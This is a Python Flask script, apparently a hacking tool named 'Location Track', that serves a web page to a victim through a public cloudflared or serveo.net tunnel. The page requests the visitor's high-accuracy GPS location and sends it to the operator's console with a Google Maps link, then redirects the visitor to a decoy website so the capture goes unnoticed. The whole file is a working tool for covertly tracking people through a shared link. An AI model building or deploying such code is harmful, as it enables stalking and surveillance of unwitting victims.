from flask import Flask, request, render_template_string
import os
import subprocess
import threading
import time
import re
import sys
import datetime

try:
    from termcolor import colored, cprint
    from colorama import init
except ImportError:
    print("Install termcolor and colorama: pip install termcolor colorama")
    sys.exit(1)

init(autoreset=True)

app = Flask(__name__)
TARGET_URL = ""

ASCII_BANNER = r"""
╔════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╗
║ 🛠  Location Track – ASCII 3D Banner #1                                                                         ║

██╗      ██████╗  ██████╗  ██████╗  ██████╗ ██╗ ██████╗ ████████╗ █████╗  ██████╗  ██████╗ 
██║     ██╔═══██╗██╔═══██╗██╔═══██╗██╔═══██╗██║██╔═══██╗╚══██╔══╝██╔══██╗██╔═══██╗██╔═══██╗
██║     ██║   ██║██║   ██║██║   ██║██║   ██║██║██║   ██║   ██║   ███████║██║   ██║██║   ██║
██║     ██║   ██║██║   ██║██║   ██║██║   ██║██║██║   ██║   ██║   ██╔══██║██║   ██║██║   ██║
███████╗╚██████╔╝╚██████╔╝╚██████╔╝╚██████╔╝██║╚██████╔╝   ██║   ██║  ██║╚██████╔╝╚██████╔╝
╚══════╝ ╚═════╝  ╚═════╝  ╚═════╝ ╚═╝ ╚═════╝    ╚═╝   ╚═╝  ╚═╝ ╚═════╝  ╚═════╝  ╚═════╝ 

║                         Developed by: dharmveer | Telegram: @Dealer_999 | Version: v1.7.0                         ║
╚════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╝
"""

def print_banner():
    cprint(ASCII_BANNER, "cyan", attrs=["bold"])

def print_menu():
    print(colored("Choose tunnel:", "cyan", attrs=['bold']))
    print(colored("[1]", "yellow", attrs=['bold']) + " cloudflared " + colored("(recommended)", "green", attrs=['bold']))
    print(colored("[2]", "yellow", attrs=['bold']) + " serveo.net")
    print(colored("[3]", "yellow", attrs=['bold']) + colored(" Localhost only", "red", attrs=['bold']))
    print()

@app.route('/')
def index():
    global TARGET_URL
    template = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Location Tracking</title>
        <style>
            body {{ margin:0; background: #222; color: #fff; display: flex; align-items: center; justify-content: center; height: 100vh; }}
            #log {{ color: red; font-size: 1.2em; }}
        </style>
    </head>
    <body>
        <div id="log">Requesting location permission...</div>
        <script>
        function log(msg) {{
          document.getElementById("log").innerText = msg;
        }}

        function redirect() {{
            if ("{TARGET_URL}") {{
                window.location.href = "{TARGET_URL}";
            }}
        }}

        if (window.isSecureContext || location.hostname === "localhost" || location.hostname === "127.0.0.1") {{
          if ("geolocation" in navigator) {{
            navigator.geolocation.getCurrentPosition(
              function(pos) {{
                fetch('/send_location', {{
                  method: 'POST',
                  headers: {{'Content-Type': 'application/json'}},
                  body: JSON.stringify({{
                    lat: pos.coords.latitude,
                    lon: pos.coords.longitude,
                    acc: pos.coords.accuracy
                  }})
                }}).then(function() {{
                    redirect(); // Server par print hone ke turant baad redirect
                }});
              }},
              function(err) {{
                log("Location permission denied or error occurred: " + err.message + " (You will be redirected in 3 seconds)");
                setTimeout(redirect, 3000);
              }},
              {{
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 0
              }}
            );
          }} else {{
            log("Geolocation is not supported in your browser! (Redirecting in 3 seconds)");
            setTimeout(redirect, 3000);
          }}
        }} else {{
          log("This page must be served over HTTPS or opened on localhost for location permission popup to work. (Redirecting in 3 seconds)");
          setTimeout(redirect, 3000);
        }}
        </script>
    </body>
    </html>
    """
    return render_template_string(template)

@app.route('/send_location', methods=['POST'])
def send_location():
    data = request.json
    lat = data.get('lat', 'N/A')
    lon = data.get('lon', 'N/A')
    acc = data.get('acc', 'N/A')
    now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    gmap = f"https://www.google.com/maps?q={lat},{lon}"
    print(f"[{now}] Real Location Coordinates:")
    print(f"Latitude: {lat}")
    print(f"Longitude: {lon}")
    print(f"Accuracy: {acc} meters")
    print(f"Google Maps: {gmap}")
    print("="*40)
    return '', 204

def run_flask():
    app.run(host='0.0.0.0', port=5000)

def start_cloudflared():
    cprint("[INFO] Starting cloudflared tunnel...", "cyan")
    proc = subprocess.Popen(
        ["cloudflared", "tunnel", "--url", "http://localhost:5000"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True
    )
    url_pattern = re.compile(r'(https://[-\w]+\.trycloudflare\.com)')
    while True:
        line = proc.stdout.readline()
        if not line:
            break
        if "trycloudflare.com" in line:
            cprint("[cloudflared] " + line.strip(), "magenta")
        match = url_pattern.search(line)
        if match:
            cprint(f"\n[PUBLIC LINK] {match.group(1)}\n", "yellow", attrs=["bold"])
            break
    return proc

def start_serveo():
    cprint("[INFO] Starting serveo.net tunnel...", "cyan")
    proc = subprocess.Popen(
        ["ssh", "-o", "StrictHostKeyChecking=no", "-R", "80:localhost:5000", "serveo.net"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True
    )
    url_pattern = re.compile(r'(https://[^\s]+\.serveo\.net)')
    while True:
        line = proc.stdout.readline()
        if not line:
            break
        if "serveo.net" in line or "Forwarding HTTP traffic" in line:
            cprint("[serveo.net] " + line.strip(), "magenta")
        match = url_pattern.search(line)
        if match:
            cprint(f"\n[PUBLIC LINK] {match.group(1)}\n", "yellow", attrs=["bold"])
            break
    return proc

if __name__ == "__main__":
    os.system('clear' if os.name == 'posix' else 'cls')
    print_banner()
    TARGET_URL = input(colored("Enter the target website link (e.g. https://google.com): ", "cyan", attrs=["bold"])).strip()
    print_menu()
    choice = input(colored("Enter your choice [1/2/3]: ", "blue", attrs=["bold"])).strip()
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    time.sleep(2)  # let Flask start

    proc = None
    if choice == '1':
        proc = start_cloudflared()
    elif choice == '2':
        proc = start_serveo()
    else:
        cprint("\n[INFO] Server running locally at http://localhost:5000\n", "cyan")

    cprint("[INFO] Press Ctrl+C to stop.", "red", attrs=["bold"])
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        cprint("\n[INFO] Stopping server and tunnel...", "red", attrs=["bold"])
        if proc:
            proc.terminate()
        sys.exit(0)

